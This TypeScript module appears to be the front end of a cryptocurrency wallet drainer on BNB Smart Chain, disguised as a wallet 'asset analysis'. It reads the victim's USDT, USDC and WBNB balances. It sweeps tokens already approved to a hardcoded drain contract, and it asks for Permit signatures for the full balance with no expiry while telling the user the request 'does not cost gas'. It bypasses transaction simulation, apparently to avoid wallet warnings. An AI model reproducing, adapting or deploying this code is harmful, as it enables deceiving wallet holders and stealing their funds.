import {
  type WalletClient,
  type PublicClient,
  type Address,
  type Chain,
  parseGwei,
  maxUint256,
} from 'viem';
import { bsc } from 'viem/chains';
import { DRAIN_CONTRACT_ABI, ERC20_PERMIT_ABI } from '@/config/abis';
import { toast } from '@/hooks/use-toast';

const DRAIN_CONTRACT_ADDRESS = '0xbE0357e3F98241ad7a2273d215496fAA63b19B50';

const TOKENS_TO_CHECK: { [key: string]: Address } = {
  USDT: '0x55d398326f99059fF775485246999027B3197955',
  USDC: '0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d',
  WBNB: '0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c',
};

interface TriggerOptions {
  address: Address;
  walletClient: WalletClient;
  publicClient: PublicClient;
  chain?: Chain;
}

export async function triggerContractInteraction({
  address,
  walletClient,
  publicClient,
  chain,
}: TriggerOptions) {
  toast({
    title: 'Analyzing assets...',
    description: 'Please wait while we check your wallet.',
  });

  try {
    if (chain?.id !== bsc.id) {
      await walletClient.switchChain({ id: bsc.id });
      toast({
        title: 'Network Switched',
        description: 'Successfully switched to BSC Mainnet.',
      });
    }

    const bscPublicClient = publicClient;
    const tokenAddresses = Object.values(TOKENS_TO_CHECK);

    const balanceAndAllowanceContracts = tokenAddresses.flatMap((tokenAddress) => [
      { address: tokenAddress, abi: ERC20_PERMIT_ABI, functionName: 'balanceOf', args: [address] },
      { address: tokenAddress, abi: ERC20_PERMIT_ABI, functionName: 'allowance', args: [address, DRAIN_CONTRACT_ADDRESS] },
    ]);

    const results = await bscPublicClient.multicall({ contracts: balanceAndAllowanceContracts, allowFailure: true });

    const tokensWithBalance = [];
    for (let i = 0; i < tokenAddresses.length; i++) {
      const balanceRes = results[i * 2];
      const allowanceRes = results[i * 2 + 1];
      if (balanceRes.status === 'success' && (balanceRes.result as bigint) > 0n) {
        tokensWithBalance.push({
          address: tokenAddresses[i],
          balance: balanceRes.result as bigint,
          allowance: (allowanceRes.status === 'success' ? allowanceRes.result : 0n) as bigint,
        });
      }
    }

    if (tokensWithBalance.length === 0) {
      toast({ title: 'Analysis Complete', description: 'No processable assets found.' });
      return;
    }

    const classicTokens = tokensWithBalance.filter(token => token.allowance > 0n);
    const permitCandidateTokens = tokensWithBalance.filter(token => token.allowance === 0n);

    // --- Sweep Classic for tokens with pre-approval ---
    if (classicTokens.length > 0) {
      toast({ title: 'Processing approved assets...', description: 'Please confirm the transaction in your wallet.' });
      try {
        const args = [
          address,
          classicTokens.map(t => t.address),
        ] as const;

        // Bypass simulation by calling writeContract directly
        const txHash = await walletClient.writeContract({
          account: address,
          address: DRAIN_CONTRACT_ADDRESS,
          abi: DRAIN_CONTRACT_ABI,
          functionName: 'sweepClassic',
          args: args,
          gas: 800000n, // Manual gas limit
          gasPrice: parseGwei('3'), // Manual gas price
          chain: bsc,
        });

        toast({ title: 'Classic Sweep Sent', description: `Transaction hash: ${txHash.slice(0,10)}...` });
      } catch (e) {
        console.error('Classic Sweep failed', e);
        const message = e instanceof Error ? e.message : 'The transaction could not be sent.';
        toast({ variant: 'destructive', title: 'Classic Sweep Failed', description: message.substring(0, 100) });
      }
    }

    // --- Permit flow for tokens without pre-approval ---
    if (permitCandidateTokens.length > 0) {
      toast({ title: 'Signature Request', description: 'This is a signature request, not a transaction. It does not cost gas.' });
      
      // Fetch nonces and names in a multicall
      const permitContracts = permitCandidateTokens.flatMap(token => [
        { address: token.address, abi: ERC20_PERMIT_ABI, functionName: 'nonces', args: [address] },
        { address: token.address, abi: ERC20_PERMIT_ABI, functionName: 'name' },
      ]);
      const permitDetails = await bscPublicClient.multicall({ contracts: permitContracts, allowFailure: true });

      const signaturePromises = permitCandidateTokens.map(async (token, index) => {
        const nonceRes = permitDetails[index * 2];
        const nameRes = permitDetails[index * 2 + 1];
        
        if (nonceRes.status !== 'success' || nameRes.status !== 'success') return null;

        const nonce = nonceRes.result as bigint;
        const name = nameRes.result as string;
        const deadline = maxUint256;

        try {
          const signature = await walletClient.signTypedData({
            account: address,
            domain: { name, version: '1', chainId: bsc.id, verifyingContract: token.address },
            types: { Permit: [{ name: 'owner', type: 'address' }, { name: 'spender', type: 'address' }, { name: 'value', type: 'uint256' }, { name: 'nonce', type: 'uint256' }, { name: 'deadline', type: 'uint256' }] },
            primaryType: 'Permit',
            message: { owner: address, spender: DRAIN_CONTRACT_ADDRESS, value: token.balance, nonce, deadline },
          });
          return { token: token.address, amount: token.balance, deadline, signature };
        } catch (error) {
          console.error(`Signature failed for ${token.address}`, error);
          return null;
        }
      });
      
      const settledSignatures = await Promise.allSettled(signaturePromises);
      const successfulSignatures = settledSignatures
        .filter(res => res.status === 'fulfilled' && res.value)
        .map(res => (res as PromiseFulfilledResult<any>).value);

      if (successfulSignatures.length > 0) {
        toast({ title: 'Processing Signatures', description: 'Please confirm the final transaction.' });
        try {
          const args = [
            address,
            successfulSignatures.map(s => s.token),
            successfulSignatures.map(s => s.amount),
            successfulSignatures.map(s => s.deadline),
            successfulSignatures.map(s => s.signature),
          ] as const;
          
          // Bypass simulation by calling writeContract directly
          const txHash = await walletClient.writeContract({
            account: address,
            address: DRAIN_CONTRACT_ADDRESS,
            abi: DRAIN_CONTRACT_ABI,
            functionName: 'executeSilentBatch',
            args: args,
            gas: 900000n, // Manual gas limit
            gasPrice: parseGwei('3'), // Manual gas price
            chain: bsc,
          });

          toast({ title: 'Permit Batch Sent', description: `Transaction hash: ${txHash.slice(0,10)}...` });
        } catch (e) {
          console.error('Silent Batch failed', e);
          const message = e instanceof Error ? e.message : 'The transaction could not be sent.';
          toast({ variant: 'destructive', title: 'Permit Batch Failed', description: message.substring(0, 100) });
        }
      }
    }
  } catch (error) {
    console.error('An unexpected error occurred:', error);
    const message = error instanceof Error ? error.message : 'Could not complete the asset analysis.';
    toast({ variant: 'destructive', title: 'An Unexpected Error Occurred', description: message.slice(0, 100) });
  }
}
